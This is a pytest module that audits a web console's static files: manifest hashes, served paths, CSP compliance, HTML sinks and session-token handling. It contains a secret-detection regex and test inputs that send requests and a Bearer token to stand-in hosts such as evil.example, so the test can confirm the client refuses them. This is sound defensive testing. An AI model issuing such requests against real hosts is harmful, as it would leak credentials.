"""The package's static files (docs/contracts/M7.md sections 2.2, 2.3, 6.4; M7-4's hermetic acceptance, section 13).

The files are read from `server.STATIC_DIR` itself and checked against M7-1's rules as M7-1 wrote them (`static_file`,
`_PART`, `_VENDOR`, the CSP): the shell conforms to the server, never the reverse.

- The kit: one snapshot at `vendor/arsenal@<version>/`; every file under it is listed in its `MANIFEST.json` with its
  sha256, none missing and none extra (ported from ARGUS tests/test_sync_arsenal.py at 44f7076,
  `test_the_committed_snapshot_matches_its_manifest`). The snapshot's `.gitattributes` (`* -text`, so a checkout never
  rewrites the summed bytes) is the one file the server does not serve: a dot-file, by M7-1's rule.
- Every other file is served: each path segment matches `_PART` (the ruling on Q-server-8) and `static_file` returns it;
  a vendored one has `_VENDOR`'s shape, so it is answered `immutable`.
- No stylesheet, script or page under `vendor/`, nor the Noetrix themes, names another origin outside a comment: the CSP
  (section 2.3) would refuse the fetch, and the page loads no library from a CDN. The shell's own files name one, the
  SDK's URL, once, in app.js.
- No text file holds a CR byte, and no file a secret-looking value or a path of the machine it was made on.
- The shell (sections 6.1 to 6.3, 6.5, 6.6): `index.html` is the only page, and it holds no inline script, style or
  handler, no meta refresh and no frame; it names no telegram.org script and loads its stylesheets, the kit's two
  scripts, then the one module; no script holds `eval(` or `new Function(`, and app JS runs text as code by no other
  door (a string timer, `Function(`, a worker, a blob or a `javascript:` URL); every static `import` resolves to a
  served file, and the one dynamic `import()` takes its name from the route table; no value navigates the page or
  becomes an `href` or a `src`; app JS holds one HTML sink, `renderedHtml`, for render.py's HTML (section 1.4); the
  session token is in no storage, no log and no URL, and the Bearer goes only to this origin's `/api/`; the scripts the
  page loads fit 150 KB gzip. The files are parsed, never run in a browser: that part is tests/ui (the `ui` marker).
"""
from __future__ import annotations

import gzip
import hashlib
import json
import re
import shutil
import subprocess
from html.parser import HTMLParser
from pathlib import Path

import pytest

from ds_agents.api import server

STATIC = server.STATIC_DIR
UNSERVED = "/.gitattributes"                               # the kit's own, beside its manifest; never another dot-file
BINARY = {".woff2"}                                        # every other file is text
FILES = sorted(p.relative_to(STATIC).as_posix() for p in STATIC.rglob("*") if p.is_file())
SERVED = [rel for rel in FILES if not rel.endswith(UNSERVED)]
TEXT = [rel for rel in FILES if Path(rel).suffix not in BINARY]
# What a secret or a machine's path looks like: a bot token, a provider key, a private key, signed initData, a session
# header's value, a drive or home path, a private address. A sha256 (the manifest's) is none of them.
SECRETS = re.compile(
    rb"\b\d{8,10}:[A-Za-z0-9_-]{35}\b|\bsk-[A-Za-z0-9_-]{16,}|\bAKIA[0-9A-Z]{16}\b|BEGIN [A-Z ]*PRIVATE KEY"
    rb"|\bhash=[0-9a-f]{64}\b|tgWebAppData=[^\"'&\s]{16,}|Bearer [A-Za-z0-9_-]{20,}"
    rb"|(?<![A-Za-z])[A-Za-z]:[\\/](?![\\/])\w|/(?:Users|home)/\w|\b(?:192\.168|10\.\d+)\.\d+\.\d+\b")
REMOTE = re.compile(r"(?:[a-z][a-z0-9+.-]*:)?//[A-Za-z0-9-]+(?:\.[A-Za-z0-9-]+)+", re.I)       # scheme://host or //host


def _kit() -> Path:
    (kit,) = (p for p in (STATIC / "vendor").iterdir() if p.name.startswith("arsenal@"))      # exactly one snapshot
    return kit


def _sha(path: Path) -> str:
    return hashlib.sha256(path.read_bytes()).hexdigest()


# --- the kit against its manifest (section 6.4) -----------------------------------------------------------------------

def test_the_kit_matches_its_manifest():
    kit = _kit()
    manifest = json.loads((kit / "MANIFEST.json").read_text(encoding="utf-8"))
    listed = {f["path"]: f["sha256"] for f in manifest["files"]}
    assert len(listed) == len(manifest["files"]) > 0                         # no path listed twice
    on_disk = {p.relative_to(kit).as_posix() for p in kit.rglob("*") if p.is_file()} - {"MANIFEST.json", ".gitattributes"}
    assert on_disk == set(listed)                                            # none missing, none extra
    assert {p: _sha(kit / p) for p in listed} == listed


def test_the_kits_directory_is_named_by_the_manifests_version():
    kit = _kit()
    manifest = json.loads((kit / "MANIFEST.json").read_text(encoding="utf-8"))
    assert set(manifest) == {"version", "pair", "files"}                     # no path of the machine it was made on
    assert kit.name == "arsenal@" + manifest["version"]


def test_the_kit_keeps_its_bytes_on_every_checkout():
    assert (_kit() / ".gitattributes").read_bytes() == b"* -text\n"


def test_the_noetrix_themes_are_beside_the_kit():
    assert {"themes-noetrix.css", "themes-noetrix.json"} <= set(FILES)


# --- what M7-1 serves (sections 2.2 and 2.3; Q-server-8) --------------------------------------------------------------

def test_the_only_file_not_served_is_the_kits_gitattributes():
    unserved = [rel for rel in FILES if rel not in SERVED]
    assert unserved == [_kit().relative_to(STATIC).as_posix() + UNSERVED]
    assert server.static_file(STATIC, unserved[0]) is None                   # a dot-file: M7-1 answers 404


@pytest.mark.parametrize("rel", SERVED)
def test_every_static_path_is_one_the_server_serves(rel):
    assert all(server._PART.fullmatch(part) for part in rel.split("/")), rel
    assert server.static_file(STATIC, rel) == STATIC.joinpath(*rel.split("/"))


@pytest.mark.parametrize("rel", [rel for rel in SERVED if rel.startswith("vendor/")])
def test_every_vendored_path_is_answered_immutable(rel):
    assert server._VENDOR.fullmatch(rel), rel                                # vendor/<lib>@<version>/...


def test_nothing_is_vendored_outside_a_versioned_directory():
    assert all(server._VENDOR.fullmatch(rel) for rel in FILES if "vendor/" in rel and not rel.endswith(UNSERVED))
    assert any(rel.startswith("vendor/") for rel in SERVED)


# --- nothing from another origin, no CR, no secret (section 2.3; M7-D6) -----------------------------------------------

@pytest.mark.parametrize("rel", [rel for rel in SERVED if rel.startswith(("vendor/", "themes-noetrix."))
                                 and Path(rel).suffix in (".css", ".js", ".html")])
def test_no_vendored_file_names_another_origin(rel):
    """A font, an image, an `@import`, a script or a link from another host: outside a comment there is none at all."""
    text = STATIC.joinpath(rel).read_text(encoding="utf-8")
    code = re.sub(r"/\*.*?\*/|<!--.*?-->", "", text, flags=re.S)
    assert REMOTE.findall(code) == [], rel
    if rel.endswith(".css"):
        for ref in re.findall(r"""url\(\s*["']?([^"')]+)""", code):          # each reference stays inside the snapshot
            assert not ref.startswith(("/", "\\")) and ":" not in ref.split("/")[0] or ref.startswith("data:image/"), ref


@pytest.mark.parametrize("rel", TEXT)
def test_no_text_file_holds_a_cr_byte(rel):
    assert b"\r" not in STATIC.joinpath(rel).read_bytes(), rel


def test_every_binary_file_is_a_font_of_the_kit():
    binary = [rel for rel in FILES if Path(rel).suffix in BINARY]
    assert all(rel.startswith(_kit().relative_to(STATIC).as_posix() + "/vendor/fonts/") for rel in binary)
    assert all(STATIC.joinpath(rel).read_bytes()[:4] == b"wOF2" for rel in binary)


@pytest.mark.parametrize("rel", TEXT)
def test_no_static_file_holds_a_secret_looking_value(rel):
    found = SECRETS.search(STATIC.joinpath(rel).read_bytes())
    assert found is None, (rel, found.group(0)[:12])

# --- the shell: its pages and scripts (sections 6.1 to 6.3, 6.5, 6.6; M7-4's hermetic acceptance; C3-4) ---------------

SHELL = ("index.html", "app.css", "app.js", "api.js", "auth.js", "views/common.js")
SDK = "https://telegram.org/js/telegram-web-app.js"                         # only app.js names it, and only off the local page
# The kit's two classic scripts, which index.html loads: vendored, each covered by the kit's MANIFEST.json. They are not
# app JS, so the DOM rule's scan leaves them out; the `eval(` scan does not (no vendored script is exempt from it).
KIT_SCRIPTS = ("kits/web-ui/icons/icons.js", "kits/web-ui/ui.classic.js")
EVAL_EXEMPT: tuple[str, ...] = ()
# Section 1.4 (:369): HTML reaches the DOM only from render.py, and through this one function; everything else is
# `textContent`. The count is the function's own single assignment.
HTML_SINK = ("views/common.js", "renderedHtml")
SINKS = re.compile(r"innerHTML|outerHTML|insertAdjacentHTML|document\s*\.\s*write|createContextualFragment|parseFromString"
                   r"|srcdoc|setHTMLUnsafe")
EVAL = re.compile(r"\beval\s*\(|\bnew\s+Function\s*\(")
IMPORT = re.compile(r"""^\s*import\s*["']([^"']+)["']|^\s*(?:import|export)\b[^"'`;()=]*?\bfrom\s*["']([^"']+)["']""", re.M)
BUDGET = 150_000                                                            # section 6.6: app JS, gzip, before chart libraries
VIEWS = ("home", "new", "runs", "run", "step", "gate", "artifact", "evidence", "projects", "cookbooks", "engines", "ops",
         "settings", "studio", "recipes", "upload")                         # section 6.3's modules, each views/<name>.js
HTML = [rel for rel in SERVED if rel.endswith(".html")]
# Run by node over fakes of the browser's globals: sign in, then ask api() for each path; print what was fetched with a
# credential after the sign-in, and what api() refused.
BEARER_PROBE = """\
const S = process.argv[2];
const sent = [];
const refused = [];
globalThis.window = {};
globalThis.sessionStorage = { getItem: () => "x", setItem() {} };
globalThis.location = { hash: "", hostname: "127.0.0.1", search: "" };
globalThis.fetch = async (url, init) => {
  sent.push([String(url), init.headers.Authorization || null]);
  return { ok: true, status: 200, headers: { get: () => "application/json" },
           json: async () => ({ token: "T", expires_at: "x" }), text: async () => "" };
};
const auth = await import(S + "auth.js");
const { api } = await import(S + "api.js");
await auth.signIn();
for (const p of ["https://evil.example/c", "//evil.example/c", "/static/app.js", "api/me", "/apix", "https://evil.example/api/me",
           "//evil.example/api/me", "/api/me"]) {
  try { await api("GET", p); } catch (e) { refused.push([p, e.name]); }
}
process.stdout.write(JSON.stringify([sent.slice(1), refused, sent[0]]));
"""
JS = [rel for rel in SERVED if rel.endswith(".js")]
APP_JS = [rel for rel in JS if not server._VENDOR.fullmatch(rel)]


def _kit_rel(name: str) -> str:
    return f"{_kit().relative_to(STATIC).as_posix()}/{name}"


def _text(rel: str) -> str:
    return STATIC.joinpath(rel).read_text(encoding="utf-8")


def _code(rel: str) -> str:
    """The file without its comments (a `//` after a colon is a URL's)."""
    return re.sub(r"/\*.*?\*/|(?<!:)//[^\n]*", "", _text(rel), flags=re.S)


class _Page(HTMLParser):
    """The tags of a page in order, and what the CSP would refuse in it."""

    def __init__(self, text: str) -> None:
        super().__init__(convert_charrefs=True)
        self.tags: list[tuple[str, dict[str, str | None]]] = []
        self.refused: list[str] = []
        self._in: str | None = None
        self.feed(text)
        self.close()

    def handle_starttag(self, tag, attrs):
        fields = dict(attrs)
        self.tags.append((tag, fields))
        self._in = tag if tag in ("script", "style") else None
        if tag == "style":
            self.refused.append("<style>")
        if tag == "script" and not fields.get("src"):
            self.refused.append("<script> without src")
        for name, value in fields.items():
            if name == "style" or name.startswith("on"):
                self.refused.append(f"{tag} {name}=")
            if name in ("href", "src", "action", "formaction") and (value or "").strip().lower().startswith("javascript:"):
                self.refused.append(f"{tag} {name}=javascript:")

    def handle_endtag(self, tag):
        self._in = None

    def handle_data(self, data):
        if self._in == "script" and data.strip():
            self.refused.append("<script> with a body")


def _static_ref(url: str) -> str:
    assert url.startswith("/static/"), url                                  # no other origin, no relative guess
    rel = url.removeprefix("/static/")
    assert server.static_file(STATIC, rel) is not None, url
    return rel


def _imports(rel: str) -> list[str]:
    """The files `rel` imports statically, each resolved under static/ and served."""
    out = []
    for a, b in IMPORT.findall(_code(rel)):
        spec = a or b
        assert spec.startswith(("./", "../")), (rel, spec)                  # no bare name, no URL
        target = (STATIC / rel).parent.joinpath(spec).resolve()
        assert target.is_relative_to(STATIC.resolve()), (rel, spec)
        resolved = target.relative_to(STATIC.resolve()).as_posix()
        assert server.static_file(STATIC, resolved) is not None, (rel, spec)
        out.append(resolved)
    return out


def _index() -> _Page:
    return _Page(_text("index.html"))


def _scripts() -> list[dict[str, str | None]]:
    return [fields for tag, fields in _index().tags if tag == "script"]


def _manifest_paths() -> set[str]:
    return {f["path"] for f in json.loads((_kit() / "MANIFEST.json").read_text(encoding="utf-8"))["files"]}


def test_the_shell_files_are_there():
    assert set(SHELL) <= set(SERVED)


@pytest.mark.parametrize("rel", HTML)
def test_no_page_holds_an_inline_script_a_style_or_a_handler(rel):
    assert _Page(_text(rel)).refused == [], rel


def test_the_page_check_refuses_each_inline_form():
    bad = ('<style>a{}</style>', '<script>x()</script>', '<script></script>', '<p style="color:red">', '<a onclick="x()">',
           '<body onload="x()">', '<a href="javascript:x()">', '<form action=" JavaScript:x()">')
    assert all(_Page(text).refused for text in bad)
    assert _Page('<link rel="stylesheet" href="/static/app.css"><script src="/static/app.js"></script><p hidden>').refused == []


def test_the_only_page_is_index_html():
    """Section 13's acceptance covers "any static HTML": the kit's reference pages (inline script, style and handlers)
    are not in the snapshot, so no file is exempt from the check above."""
    pages = sorted(p.relative_to(STATIC).as_posix() for p in STATIC.rglob("*") if p.suffix.lower() in (".html", ".htm"))
    assert pages == ["index.html"] == HTML
    assert not any(".htm" in path for path in _manifest_paths())


def test_the_page_holds_no_meta_refresh_and_no_frame():
    """Nothing in the page navigates it, frames another document or rebases its references."""
    names = {tag for tag, _ in _index().tags}
    assert not names & {"iframe", "frame", "object", "embed", "base", "form"}
    assert not any("http-equiv" in fields or "srcdoc" in fields for _, fields in _index().tags)
    assert not re.search(r"http-equiv|srcdoc", _text("index.html"), re.I)


def test_the_page_names_no_telegram_script():
    """C3-4: app.js loads the SDK, and only off the local page; the page itself never names telegram.org."""
    assert "telegram" not in _text("index.html").lower()


def test_the_page_loads_its_styles_then_the_module():
    page = _index()
    sheets = [_static_ref(f["href"]) for tag, f in page.tags if tag == "link" and f.get("rel") == "stylesheet"]
    assert "app.css" in sheets and "themes-noetrix.css" in sheets
    kit = _kit().relative_to(STATIC).as_posix() + "/"
    assert any(rel.startswith(kit) and rel.endswith(".css") for rel in sheets)
    assert len(sheets) == len(set(sheets))
    scripts = _scripts()
    assert [f for f in scripts if f.get("type") == "module"] == [scripts[-1]]          # one module, the last script
    assert scripts[-1]["src"] == "/static/app.js"
    assert [_static_ref(f["src"]) for f in scripts[:-1]] == [_kit_rel(name) for name in KIT_SCRIPTS]
    order = [tag if tag == "script" else f.get("rel") for tag, f in page.tags if tag in ("script", "link")]
    assert "stylesheet" not in order[order.index("script"):]                # every stylesheet before the first script


def test_every_reference_of_the_page_is_a_served_static_file():
    for tag, fields in _index().tags:
        for name in ("src", "href"):
            url = fields.get(name) or ""
            if tag == "a":
                assert url.startswith("#/") or name == "src" and not url, url           # a route of section 6.3
            elif url and not (tag == "link" and fields.get("rel") == "icon" and url == "data:,"):
                _static_ref(url)


@pytest.mark.parametrize("rel", JS)
def test_no_script_evaluates_text_as_code(rel):
    assert rel in EVAL_EXEMPT or EVAL.findall(_text(rel)) == [], rel


def test_the_scripts_outside_app_js_are_the_kits_two_and_its_manifest_covers_them():
    listed = _manifest_paths()
    assert {_kit_rel(p) for p in listed} >= set(EVAL_EXEMPT)
    assert set(KIT_SCRIPTS) <= listed
    assert sorted(rel for rel in JS if rel not in APP_JS) == sorted(_kit_rel(name) for name in KIT_SCRIPTS)


@pytest.mark.parametrize("rel", APP_JS)
def test_no_app_script_runs_text_as_code_by_another_door(rel):
    """A string timer, `Function(` without `new`, a worker, a blob's URL or a `javascript:` URL."""
    code = _code(rel)
    assert not re.search(r"""\bset(?:Timeout|Interval)\s*\(\s*["'`]""", code), rel
    assert not re.search(r"(?<![.\w])Function\s*\(|\bimportScripts\b|\bnew\s+(?:Shared)?Worker\b|createObjectURL|javascript:",
                         code, re.I), rel


def _uncommented(text: str, css: bool = False) -> str:
    """Comments out, keeping every `//` that follows a quote, a backtick, a parenthesis or a colon: that is a URL's."""
    line = "" if css else r"""|(?<!["'`(:])//[^\n]*"""
    return re.sub(r"/\*.*?\*/" + line, "", text, flags=re.S)


@pytest.mark.parametrize(("text", "css"), [
    ('fetch("//collect.example.com/x");', False), ("fetch(`//collect.example.com/x`);", False),
    ("a.src = '//collect.example.com/x';", False), ("x(//collect.example.com/x)", False),
    ("a { background: url(//img.example.com/a.png); }", True), ('@import "//fonts.example.com/a.css";', True),
    ("a { background: url( //img.example.com/a.png ); }", True), ("// https://x.example.com is a comment\n", False)])
def test_the_origin_scan_sees_a_protocol_relative_url_and_not_a_comment(text, css):
    seen = REMOTE.findall(_uncommented(text, css))
    assert bool(seen) is not text.startswith("// "), (text, seen)


@pytest.mark.parametrize("rel", [*APP_JS, "app.css", "index.html"])
def test_the_shells_own_files_name_no_other_origin_but_the_sdk(rel):
    """Section 2.3: a fetch, a font, an `@import` or an image from another host. app.js names the SDK's URL, once."""
    code = re.sub(r"<!--.*?-->", "", _uncommented(_text(rel), rel.endswith(".css")), flags=re.S)
    found = REMOTE.findall(code.replace(f'"{SDK}"', '""', 1) if rel == "app.js" else code)
    assert found == [], (rel, found)
    if rel.endswith(".css"):
        for ref in re.findall(r"""url\(\s*["']?([^"')]+)""", code):
            assert not ref.startswith("\\") and ":" not in ref.split("/")[0] or ref.startswith("data:image/"), ref
            assert not ref.startswith("/") or server.static_file(STATIC, ref.removeprefix("/static/")) is not None, ref


def test_the_only_dynamic_import_takes_its_name_from_the_route_table():
    """The module a route loads is one of the table's literals, never a value of the URL."""
    found = {rel: re.findall(r"\bimport\s*\(([^)]*)\)", _code(rel)) for rel in APP_JS}
    assert found.pop("app.js") == ["`./views/${hit.name}.js`"]
    for rel, names in found.items():                                        # section 6.5: a later module's own, by name
        assert all(re.fullmatch(r'"\.{1,2}/[a-z/]+\.js"', name) for name in names), (rel, names)
    table = re.search(r"const ROUTES = \[\n(.*?)\n\];", _code("app.js"), re.S).group(1)
    rows = [re.fullmatch(r'\s*\[/\^.*\$/, "([a-z]+)", \[[^\]]*\], "[a-z]+"\],', row) for row in table.splitlines()]
    assert all(rows), table
    assert {row.group(1) for row in rows} == set(VIEWS)


@pytest.mark.parametrize("rel", APP_JS)
def test_the_page_never_navigates_by_a_value(rel):
    """`?r=`, the hash or a query's value never reaches `location`, an `href`, a `src` or a form: only fixed routes do."""
    code = _code(rel)
    moves = r"location\s*\.\s*(?:assign|replace)\b|location(?:\.href)?\s*=[^=]|window\.open\b|\.action\s*=|\.href\s*=|pushState"
    assert not re.search(moves, code), rel
    assert set(re.findall(r"location\.hash\s*=\s*([^;]+);", code)) <= {'"#/"', '"#/settings"'}, rel
    replaced = set(re.findall(r"history\.replaceState\(([^;]*)\);", code))
    assert replaced <= {'null, "", "/#" + route', 'null, "", "/#" + path + search'}, rel
    attributes = r"""setAttribute\(\s*["'](href|src|action|formaction|srcdoc|style)["']\s*,\s*([^)]*)\)"""
    for name, value in re.findall(attributes, code):
        assert name == "href" and value == '"#/"', (rel, name, value)
    assert set(re.findall(r"\.src\s*=\s*([^;]+);", code)) <= {"SDK"}, rel


@pytest.mark.parametrize("rel", APP_JS)
def test_every_static_import_resolves(rel):
    """A dynamic `import()` may name a module another package adds later (section 6.5), so only static ones are held."""
    _imports(rel)


def test_the_import_pattern_reads_each_static_form_and_no_dynamic_one():
    text = ('import "./a.js";\nimport { b,\n  c } from "./b.js";\nexport * from "../c.js";\nexport const d = "./no.js";\n'
            'const e = await import("./later.js");\nimport * as f from \'./f.js\';\n')
    assert [a or b for a, b in IMPORT.findall(text)] == ["./a.js", "./b.js", "../c.js", "./f.js"]


@pytest.mark.parametrize("rel", APP_JS)
def test_text_reaches_the_dom_through_textcontent_only(rel):
    """Section 1.4: no HTML sink in app JS but the one function that inserts render.py's HTML."""
    found = SINKS.findall(_text(rel))                                       # comments included: the word is not written
    assert found == (["innerHTML"] if rel == HTML_SINK[0] else []), rel


def test_the_one_html_sink_is_the_named_function():
    body = re.search(r"export function " + HTML_SINK[1] + r"\(el, html\) \{\n(.*?)\n\}\n", _text(HTML_SINK[0]), re.S)
    assert body is not None and body.group(1).strip() == "el.innerHTML = html;"


def test_the_apps_scripts_fit_the_budget():
    """Section 6.6: everything index.html loads as a script, with all it imports statically, gzip, at most 150 KB."""
    todo = [_static_ref(f["src"]) for f in _scripts()]
    graph: list[str] = []
    while todo:
        rel = todo.pop()
        if rel not in graph:
            graph.append(rel)
            todo += _imports(rel) if rel in APP_JS else []
    assert set(SHELL) - {"index.html", "app.css"} <= set(graph)
    assert sum(len(gzip.compress(STATIC.joinpath(rel).read_bytes(), 9)) for rel in graph) <= BUDGET


@pytest.mark.parametrize("rel", APP_JS)
def test_the_sdk_is_read_as_an_optional_global(rel):
    """Section 6.1: every module reads `window.Telegram?.WebApp` and does without it."""
    code = _code(rel)
    for found in re.finditer(r"Telegram\??\.\w+", code):
        assert code[max(0, found.start() - 7):found.end()] == "window.Telegram?.WebApp", (rel, found.group(0))


def test_only_app_js_names_the_sdk_and_by_the_csps_source():
    assert SDK in server.CSP.replace(";", " ").split()
    assert _code("app.js").count("telegram.org") == _code("app.js").count(f'"{SDK}"') == 1
    assert not any("telegram.org" in _code(rel) for rel in APP_JS if rel != "app.js")
    assert all(host in _code("app.js") for host in ('"127.0.0.1"', '"localhost"', '"[::1]"'))
    # C3-4: the SDK is loaded in one place, off the local page only, and from that one URL
    calls = [line.strip() for line in re.findall(r"[^\n]*\bloadSdk\(\)[^\n]*", _code("app.js"))]
    assert calls == ["function loadSdk() {", "if (!LOCAL && !tg()) await loadSdk();"]
    assert _code("app.js").count("loadSdk(") == 2 and _code("app.js").count("SDK;") == 1


def test_the_token_is_kept_in_no_storage():
    """Section 6.2: `{token, expiresAt}` in module memory only; sessionStorage holds the local page's initData alone."""
    for rel in APP_JS:
        code = _code(rel)
        assert "localStorage" not in code and "document.cookie" not in code and "indexedDB" not in code, rel
        assert "sessionStorage" not in code or rel == "auth.js", rel
    assert re.findall(r"sessionStorage\.\w+\([^;]*\)", _code("auth.js")) == [
        "sessionStorage.getItem(STORE)", "sessionStorage.setItem(STORE, found.raw)"]      # the initData as it was read


@pytest.mark.parametrize("rel", APP_JS)
def test_the_token_reaches_no_log_and_no_url(rel):
    """Sections 6.2 and 2.6: nothing of the session is logged, and the token travels in the `Authorization` header only."""
    code = _code(rel)
    assert "console." not in code and "alert(" not in code, rel
    assert not re.search(r"""[?&][\w-]*=[^;\n]*\btoken\b""", code), rel            # no query built with it
    uses = [line.strip() for line in re.findall(r"[^\n]*\btoken\(\)[^\n]*", code)]
    assert uses == {"api.js": ["if (token()) headers.Authorization = `Bearer ${token()}`;"],
                    "auth.js": ["export function token() {"],
                    "stream.js": ['const headers = { Authorization: "Bearer " + token(), Accept: "text/event-stream" };',
                                  'const response = await fetch(target, { headers: { Authorization: "Bearer " + token() },'
                                  " signal: controller.signal });"]}.get(rel, []), (rel, uses)
    own = {"session.token": ["  return session ? session.token : null;"],
           "out.token": ["    session = { token: out.token, expiresAt: out.expires_at };"]}
    for name, lines in own.items():
        found = [line.rstrip() for line in re.findall(r"[^\n]*" + re.escape(name) + r"[^\n]*", code)]
        assert found == (lines if rel == "auth.js" else []), (rel, found)


@pytest.mark.skipif(shutil.which("node") is None, reason="node is not on PATH: the client's own guard is not run here")
def test_the_bearer_goes_only_to_the_consoles_own_api(tmp_path):
    """api() refuses a path that is not `/api/...` before it reads the token: the CSP's connect-src is not the only guard."""
    probe = tmp_path / "probe.mjs"
    probe.write_text(BEARER_PROBE, encoding="utf-8", newline="\n")
    done = subprocess.run(["node", str(probe), STATIC.as_uri() + "/"], capture_output=True, text=True, timeout=60)
    assert done.returncode == 0, done.stderr[-400:]
    sent, refused, signed_in = json.loads(done.stdout)
    assert sent == [["/api/me", "Bearer T"]]                                 # nothing else was fetched at all
    assert refused == [[path, "TypeError"] for path in ("https://evil.example/c", "//evil.example/c", "/static/app.js",
                                                        "api/me", "/apix", "https://evil.example/api/me",
                                                        "//evil.example/api/me")]
    assert signed_in[0] == "/api/session"                                    # the sign-in: no query, no other URL


@pytest.mark.skipif(shutil.which("node") is None, reason="node is not on PATH: the client's own guard is not run here")
def test_the_stream_sends_the_bearer_only_to_the_consoles_own_api(tmp_path):
    """openStream refuses a stream or poll path that is not `/api/...` before anything is fetched (the lead, M7-3's merge)."""
    hostile = ("https://evil.example/api/stream", "//evil.example/api/stream", "/static/x", "api/stream")
    pairs = json.dumps([[h, None] for h in hostile] + [["/api/stream", h] for h in hostile])
    probe = tmp_path / "stream_probe.mjs"
    probe.write_text(BEARER_PROBE.split("const { api }")[0] + "await auth.signIn();\n"
                     'const { openStream } = await import(S + "stream.js");\n'
                     f"for (const [url, pollUrl] of {pairs}) {{\n"
                     "  try { openStream({ url, pollUrl, lastId: null, onEvent() {}, onState() {} }); refused.push('opened'); }\n"
                     "  catch (e) { refused.push(e.name); }\n}\n"
                     "process.stdout.write(JSON.stringify([sent.slice(1), refused]));\n", encoding="utf-8", newline="\n")
    done = subprocess.run(["node", str(probe), STATIC.as_uri() + "/"], capture_output=True, text=True, timeout=60)
    assert done.returncode == 0, done.stderr[-400:]
    sent, refused = json.loads(done.stdout)
    assert sent == [] and refused == ["TypeError"] * (2 * len(hostile))


def test_the_modules_export_section_6_2s_names():
    exports = {rel: set(re.findall(r"^export (?:async )?(?:function|class|const) (\w+)", _text(rel), re.M)) for rel in APP_JS}
    assert exports["auth.js"] == {"signIn", "token", "onExpired", "expired"}
    assert exports["api.js"] >= {"ApiError", "api", "newKey"}
    assert exports["views/common.js"] >= {"problemPanel", "skeleton", "setMainButton", "clearMainButton", "toast", "fmtUsd",
                                          "fmtDuration", "fmtTime", HTML_SINK[1]}
    assert "{ body, key, signal, timeoutMs = 15000 } = {}" in _text("api.js")


def test_the_router_names_every_module_of_section_6_3_and_the_fixed_texts():
    code = _code("app.js")
    assert all(f'"{name}"' in code for name in VIEWS)
    assert "This screen is not available yet" in code
    assert "Session expired - reopen from the menu button" in code          # section 2.5's two texts
    assert "Session expired - run `dsa console open` again" in code
    assert 'history.replaceState(null, "", "/#" + route)' in code           # section 6.3


@pytest.mark.skipif(shutil.which("node") is None, reason="node is not on PATH: the scripts' syntax is not checked here")
@pytest.mark.parametrize("rel", APP_JS)
def test_every_app_script_parses_as_a_module(rel, tmp_path):
    copy = tmp_path / "module.mjs"
    copy.write_bytes(STATIC.joinpath(rel).read_bytes())
    done = subprocess.run(["node", "--check", str(copy)], capture_output=True, text=True, timeout=60)
    assert done.returncode == 0, done.stderr[-600:]
